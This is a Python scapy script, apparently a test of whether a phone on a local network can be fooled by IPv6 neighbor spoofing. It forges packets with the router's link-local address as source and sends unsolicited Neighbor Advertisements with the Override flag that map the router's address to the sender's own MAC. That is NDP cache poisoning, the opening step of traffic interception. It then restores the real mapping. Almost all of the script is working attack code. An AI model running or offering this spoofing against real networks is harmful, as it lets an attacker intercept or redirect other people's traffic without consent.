"""IPv6 addressing + NDP cache oracle for the phone.

1. Echo ff02::1 to learn the phone's link-local (identified by its MAC).
2. Baseline: echo the phone from the router's link-local; the reply follows
   the phone's NDP cache (router MAC if clean).
3. Send unsolicited Neighbor Advertisements claiming the router's link-local
   at our MAC (Override flag), then echo again.
4. Restore by advertising the router's real MAC.

Usage: python ndp_cache_oracle.py
"""
from __future__ import annotations

import threading
import time

from scapy.all import (Ether, ICMPv6EchoReply, ICMPv6EchoRequest,
                       ICMPv6ND_NA, ICMPv6NDOptSrcLLAddr, IPv6, get_if_hwaddr,
                       sendp, sniff)

PHONE_MAC = "<WIFI_ADDRESS>"
ROUTER_MAC = "d8:d8:66:4f:55:00"
ROUTER_LL = "fe80::1c1a:a1ff:fe91:51a5"
OUR_MAC = get_if_hwaddr("Ethernet")
OUR_LL = "fe80::de99:14cb:50ba:c364"

phone_ll: str | None = None


def discover() -> str | None:
    found: dict[str, str] = {}

    def cb(pkt):
        if (pkt.haslayer(ICMPv6EchoReply)
                and pkt[Ether].src == PHONE_MAC):
            found["ll"] = pkt[IPv6].src

    t = threading.Thread(target=lambda: sniff(
        filter="icmp6", timeout=5, prn=cb, store=False))
    t.start()
    time.sleep(0.3)
    sendp(Ether(dst="33:33:00:00:00:01", src=OUR_MAC) /
          IPv6(src=OUR_LL, dst="ff02::1") /
          ICMPv6EchoRequest(id=0x77, seq=1) / b"who", verbose=False)
    t.join()
    return found.get("ll")


def probe(label: str) -> bool:
    global phone_ll
    hit = {"r": False}

    def cb(pkt):
        if (pkt.haslayer(ICMPv6EchoReply) and pkt[Ether].src == PHONE_MAC
                and pkt[IPv6].dst == ROUTER_LL):
            hit["r"] = True

    t = threading.Thread(target=lambda: sniff(
        filter="icmp6", timeout=3, prn=cb, store=False))
    t.start()
    time.sleep(0.3)
    sendp(Ether(dst=PHONE_MAC, src=OUR_MAC) /
          IPv6(src=ROUTER_LL, dst=phone_ll) /
          ICMPv6EchoRequest(id=0x88, seq=1) / b"probe", verbose=False)
    t.join()
    print(f"  {label:<30} reply_to_us={hit['r']}", flush=True)
    return hit["r"]


def na(target_ll: str, mac: str) -> None:
    pkt = (Ether(dst=PHONE_MAC, src=OUR_MAC) /
           IPv6(src=ROUTER_LL, dst=phone_ll) /
           ICMPv6ND_NA(tgt=ROUTER_LL, R=0, S=0, O=1) /
           ICMPv6NDOptSrcLLAddr(lladdr=mac))
    sendp(pkt, verbose=False)


phone_ll = discover()
print("[*] phone link-local:", phone_ll)
if not phone_ll:
    raise SystemExit("phone did not answer ff02::1")
print("[*] baseline")
probe("baseline")
print("[*] unsolicited NA -> our MAC")
for _ in range(4):
    na(ROUTER_LL, OUR_MAC)
    time.sleep(0.1)
time.sleep(0.4)
probe("after our NA")
print("[*] restore NA -> router MAC")
for _ in range(5):
    na(ROUTER_LL, ROUTER_MAC)
    time.sleep(0.1)
probe("after restore")
